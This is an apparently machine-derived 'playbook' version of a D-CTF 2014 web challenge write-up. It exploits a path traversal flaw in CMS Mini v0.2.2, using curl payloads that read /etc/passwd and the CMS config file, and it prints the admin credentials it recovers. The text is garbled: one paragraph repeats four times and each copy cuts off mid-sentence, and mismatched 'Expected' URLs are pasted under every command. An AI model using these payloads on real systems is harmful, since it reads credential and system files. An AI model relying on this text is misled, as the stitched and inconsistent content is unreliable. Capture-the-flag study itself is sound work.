# D-CTF 2014: Web 200 – Warming

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-C093D6619EF3E150`
> Repository: ctfs/write-ups-2014
> Original path: d-ctf-2014/web-200/README.md
> Source: https://github.com/ctfs/write-ups-2014/blob/b02bcbb2737907dd0aa39c5d4df1d1e270958f54/d-ctf-2014/web-200/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** D CTF 2014
**Difficulty:** 

## Description

http://{target_ip}/ displays an image, located at /cms/roses.jpg, that says: “Roses may say “I love you,” Note the missing ” at the end – it seems this quotation is incomplete. Based on the image URL, let’s check out the /cms/ path. It redirects to /cms/admin/login.php which displays a login form. In the HTML source we find: A Google search for known CMS Mini vulnerabilities reveals multiple vulnerabilities in v0.2.2, among which file inclusion: Let’s see if the given site is vulnerable (i.e. if it’s running v0.2.2 or older): And indeed, this returns the contents of /etc/passwd as part of the response. After studying the CMS Mini source code, we learn that its configuration file is stored in

## Concept

http://{target_ip}/ displays an image, located at /cms/roses.jpg, that says: “Roses may say “I love you,” Note the missing ” at the end – it seems this quotation is incomplete. Based on the image URL, let’s check out the /cms/ path. It redirects to /cms/admin/login.php which displays a login form. In the HTML source we find: A Google search for known CMS Mini vulnerabilities reveals multiple vulnerabilities in v0.2.2, among which file inclusion: Let’s see if the given site is vulnerable (i.e. if it’s running v0.2.2 or older): And indeed, this returns the contents of /etc/passwd as part of the response. After studying the CMS Mini source code, we learn that its configuration file is stored in

## Objective

Reproduce the documented solution for D-CTF 2014: Web 200 – Warming and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Write-up
- Write-up (command 2)
- Write-up (command 3)

## Tools

curl, file

## Phases

### analysis: Write-up

http://{target_ip}/ displays an image, located at /cms/roses.jpg, that says: “Roses may say “I love you,” Note the missing ” at the end – it seems this quotation is incomplete. Based on the image URL, let’s check out the /cms/ path. It redirects to /cms/admin/login.php which displays a login form. In the HTML source we find: A Google search for known CMS Mini vulnerabilities reveals multiple vulnerabilities in v0.2.2, among which file inclusion: Let’s see if the given site is vulnerable (i.e. if

Documented artifact:
CMSmini - administration page

**Expected:** http://
[target/IP]/cmsmini/admin/edit.php?path=&name=../../../../../etc/passwd

### analysis: Write-up (command 2)

http://{target_ip}/ displays an image, located at /cms/roses.jpg, that says: “Roses may say “I love you,” Note the missing ” at the end – it seems this quotation is incomplete. Based on the image URL, let’s check out the /cms/ path. It redirects to /cms/admin/login.php which displays a login form. In the HTML source we find: A Google search for known CMS Mini vulnerabilities reveals multiple vulnerabilities in v0.2.2, among which file inclusion: Let’s see if the given site is vulnerable (i.e. if

```bash
curl 'http://{target_ip}/cms/admin/edit.php?path=&name=../../../../../../etc/passwd'
```

**Expected:** http://
[target/IP]/cmsmini/admin/edit.php?path=&name=../../../../../etc/passwd

### analysis: Write-up (command 3)

http://{target_ip}/ displays an image, located at /cms/roses.jpg, that says: “Roses may say “I love you,” Note the missing ” at the end – it seems this quotation is incomplete. Based on the image URL, let’s check out the /cms/ path. It redirects to /cms/admin/login.php which displays a login form. In the HTML source we find: A Google search for known CMS Mini vulnerabilities reveals multiple vulnerabilities in v0.2.2, among which file inclusion: Let’s see if the given site is vulnerable (i.e. if

```bash
curl -s 'http://{target_ip}/cms/admin/edit.php?path=&name=../../../../var/www/cms/admin/config.php'
…
$admin_login = 'admin';
$admin_pass = 'RosesmaysayIloveyoubutthecactussaysFuckoff';
…
```

**Expected:** http://
[target/IP]/cmsmini/admin/edit.php?path=&name=../../../../../etc/passwd

## Source

- Repository: `ctfs/write-ups-2014`
- Path: `d-ctf-2014/web-200/README.md`
- Commit: `b02bcbb2737907dd0aa39c5d4df1d1e270958f54`
- URL: https://github.com/ctfs/write-ups-2014/blob/b02bcbb2737907dd0aa39c5d4df1d1e270958f54/d-ctf-2014/web-200/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
